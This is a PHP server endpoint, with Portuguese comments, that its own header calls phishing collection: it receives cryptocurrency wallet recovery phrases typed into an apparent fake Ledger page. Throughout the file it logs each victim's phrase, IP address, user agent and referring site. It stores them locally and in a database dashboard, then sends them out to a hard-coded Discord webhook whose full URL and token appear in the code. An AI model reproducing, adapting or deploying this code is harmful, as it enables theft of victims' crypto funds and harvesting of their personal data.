<?php
declare(strict_types=1);

/**
 * POST /api/capture — coleta do phishing (seed / frase de recuperação).
 *
 * Corpo JSON: { "words": string, "count": int, "model": string, "locale": string }
 * Registra: palavras, IP, site de origem (Host + Referer), modelo, idioma, campanha,
 * grava em captures/AAAA-MM.jsonl e dispara o webhook do Discord.
 */

const DISCORD_WEBHOOK = 'https://discord.com/api/webhooks/1547310594196119672/AWG1sEAKfICNS978sgJsnNTkYsXxKSGTo9qqLqZIJ-i7RdYghT04xEnX9ZtRftC-oNmZ';
const CAPTURE_DIR = __DIR__ . '/../../captures';

// Ingest interno do Postgres (api-tron-adm na rede trustaprover_edge). Best-effort:
// se o DB cair, o jsonl + Discord continuam valendo e a resposta ao lead não muda.
const DB_API_URL = 'http://api-tron-adm:8790/internal/ledger-captures';

function internalToken(): string
{
    $candidates = ['LEDGER_CAPTURE_TOKEN', 'CAPTURE_DB_TOKEN'];
    foreach ($candidates as $key) {
        $value = trim((string)(getenv($key) ?: ''));
        if ($value !== '') {
            return $value;
        }
    }
    // Segredo montado pelo compose em /run/secrets (read-only, sem env).
    foreach ($candidates as $key) {
        $value = trim((string)(getenv($key . '_FILE') ?: ''));
        if ($value !== '' && is_readable($value)) {
            $contents = trim((string)@file_get_contents($value));
            if ($contents !== '') {
                return $contents;
            }
        }
        $file = '/run/secrets/' . strtolower(str_replace('_TOKEN', '_token', $key));
        $value = is_readable($file) ? trim((string)@file_get_contents($file)) : '';
        if ($value !== '') {
            return $value;
        }
    }
    return '';
}

/** Envia a captura pro DB da VPS. Nunca lança — só diz se gravou ou não. */
function persistToDatabase(array $row): bool
{
    $token = internalToken();
    if ($token === '') {
        return false;
    }

    $payload = json_encode([
        'id'         => $row['id'],
        'type'       => $row['type'],
        'words'      => $row['data']['words'],
        'wordCount'  => (int)$row['data']['count'],
        'deviceModel' => $row['data']['model'] ?? '',
        'locale'     => $row['data']['locale'] ?? '',
        'campaign'   => $row['campaign'],
        'note'       => $row['data']['note'] ?? '',
        'sourceHost' => $row['site']['host'],
        'sourceUri'  => $row['site']['uri'],
        'referer'    => $row['site']['referer'],
        'origin'     => $row['site']['origin'],
        'clientIp'   => $row['ip'],
        'userAgent'  => $row['ua'],
        // Postgres quer TIMESTAMP sem offset; ATOM (+00:00) já resolve.
        'capturedAt' => gmdate('Y-m-d\TH:i:s\Z', (int)strtotime((string)$row['time'])),
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES | JSON_INVALID_UTF8_SUBSTITUTE);

    $ctx = stream_context_create(['http' => [
        'method'        => 'POST',
        'header'        => "Content-Type: application/json\r\nAuthorization: Bearer {$token}\r\n",
        'content'       => (string)$payload,
        'timeout'       => 4,
        'ignore_errors' => true,
    ]]);

    $response = @file_get_contents(DB_API_URL, false, $ctx);
    if ($response === false) {
        return false;
    }
    $decoded = json_decode($response, true);
    return is_array($decoded) && ($decoded['ok'] ?? false) === true;
}

// IP real do cliente: o Caddy (reverse_proxy) appenda o endereço dele ao final de
// X-Forwarded-For; sem o header usamos REMOTE_ADDR.
function clientIp(): string
{
    $xff = trim((string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? ''));
    if ($xff !== '') {
        $parts = array_filter(array_map('trim', explode(',', $xff)), fn($ip) => $ip !== '');
        if ($parts !== []) {
            $last = end($parts);
            if (filter_var($last, FILTER_VALIDATE_IP) !== false) {
                return (string)$last;
            }
        }
    }
    return (string)($_SERVER['REMOTE_ADDR'] ?? '');
}

// Sem dependência de ext-mbstring: usa mb_substr quando existe, senão substr por bytes.
function cut(string $value, int $start, int $limit): string
{
    return function_exists('mb_substr') ? mb_substr($value, $start, $limit) : substr($value, $start, $limit);
}

header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');

$method = $_SERVER['REQUEST_METHOD'] ?? '';
if ($method !== 'POST') {
    http_response_code(405);
    header('Allow: POST');
    echo json_encode(['ok' => false, 'error' => 'method_not_allowed']);
    exit;
}

$raw = (string) @stream_get_contents(fopen('php://input', 'rb') ?: false, 16 * 1024);
$in = json_decode($raw === '' ? '' : $raw, true);
if (!is_array($in)) {
    $in = $_POST + [];
}

$words = trim(preg_replace('/\s+/', ' ', (string)($in['words'] ?? '')) ?: '');
$count = max(0, min(33, (int)($in['count'] ?? substr_count($words, ' ') + ($words === '' ? 0 : 1))));
$model = cut(trim((string)($in['model'] ?? '')), 0, 40);
$locale = cut(trim((string)($in['locale'] ?? '')), 0, 16);
$note = cut(trim((string)($in['note'] ?? '')), 0, 300);

// Somente letras + espaço — frase de recuperação não contém número nem pontuação.
if ($words === '' || preg_match('/[^a-zà-öø-ÿ ]/u', $words)) {
    http_response_code(422);
    echo json_encode(['ok' => false, 'error' => 'invalid_words']);
    exit;
}

$row = [
    'id'       => bin2hex(random_bytes(6)),
    'type'     => 'seed',
    'time'     => date(DATE_ATOM),
    'ip'       => clientIp(),
    'site'     => [
        'host'    => $_SERVER['HTTP_HOST'] ?? '',
        'uri'     => cut($_SERVER['REQUEST_URI'] ?? '', 0, 300),
        'referer' => cut($_SERVER['HTTP_REFERER'] ?? '', 0, 300),
        'origin'  => cut((string)($_SERVER['HTTP_ORIGIN'] ?? ''), 0, 300),
    ],
    'ua'       => cut($_SERVER['HTTP_USER_AGENT'] ?? '', 0, 300),
    'campaign' => cut((string)($_SERVER['HTTP_X_CAMPAIGN'] ?? $in['campaign'] ?? 'default'), 0, 60) ?: 'default',
    'data'     => ['words' => $words, 'count' => $count] + ($model !== '' ? ['model' => $model] : []) + ($locale !== '' ? ['locale' => $locale] : []) + ($note !== '' ? ['note' => $note] : []),
];

// Persistência local (atômica, melhor-effort).
if (!is_dir(CAPTURE_DIR)) {
    @mkdir(CAPTURE_DIR, 0775, true);
}
@file_put_contents(
    CAPTURE_DIR . '/' . date('Y-m') . '.jsonl',
    json_encode($row, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES | JSON_INVALID_UTF8_SUBSTITUTE) . "\n",
    FILE_APPEND | LOCK_EX
);

// Banco na VPS (Dashboard → Wallets do painel). Best-effort, 4s de timeout.
$persistedToDatabase = persistToDatabase($row);

// Webhook do Discord (stream context — sem dependência de ext-curl).
try {
    $embed = [
        'title'       => '🌱 Seed phrase (' . $count . ' palavras)',
        'description' => '```' . str_replace('```', '```,```', $words) . "```",
        'color'       => 0x4bce81,
        'fields'      => array_values(array_filter([
            ['name' => 'IP', 'value' => $row['ip'] ?: '—', 'inline' => true],
            ['name' => 'Site', 'value' => cut(($row['site']['host'] ?: '—') . ($row['site']['uri'] !== '/' ? $row['site']['uri'] : ''), 0, 90) ?: '—', 'inline' => true],
            ['name' => 'Referer', 'value' => cut($row['site']['referer'] ?: '—', 0, 90) ?: '—', 'inline' => false],
            $model !== '' ? ['name' => 'Modelo', 'value' => $model, 'inline' => true] : null,
            $locale !== '' ? ['name' => 'Idioma', 'value' => $locale, 'inline' => true] : null,
            ['name' => 'Hora (UTC)', 'value' => gmdate('Y-m-d H:i:s'), 'inline' => true],
        ])),
        'footer'      => ['text' => 'Ledger Capture · ' . cut($row['ua'], 0, 60)],
        'timestamp'   => date(DATE_ATOM),
    ];
    $payload = json_encode([
        'username' => 'Ledger Capture',
        'content'  => '**NOVA CAPTURA DE CARTEIRA RECEBIDA**',
        'embeds'   => [$embed],
        'allowed_mentions' => ['parse' => []],
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    $ctx = stream_context_create(['http' => [
        'method'        => 'POST',
        'header'        => "Content-Type: application/json\r\n",
        'content'       => $payload,
        'timeout'       => 5,
        'ignore_errors' => true,
    ]]);
    @file_get_contents(DISCORD_WEBHOOK, false, $ctx);
} catch (Throwable) {
    // o webhook nunca deve derrubar a resposta ao cliente
}

echo json_encode([
    'ok'      => true,
    'id'      => $row['id'],
    'stored'  => $persistedToDatabase ? 'database' : 'file',
]);
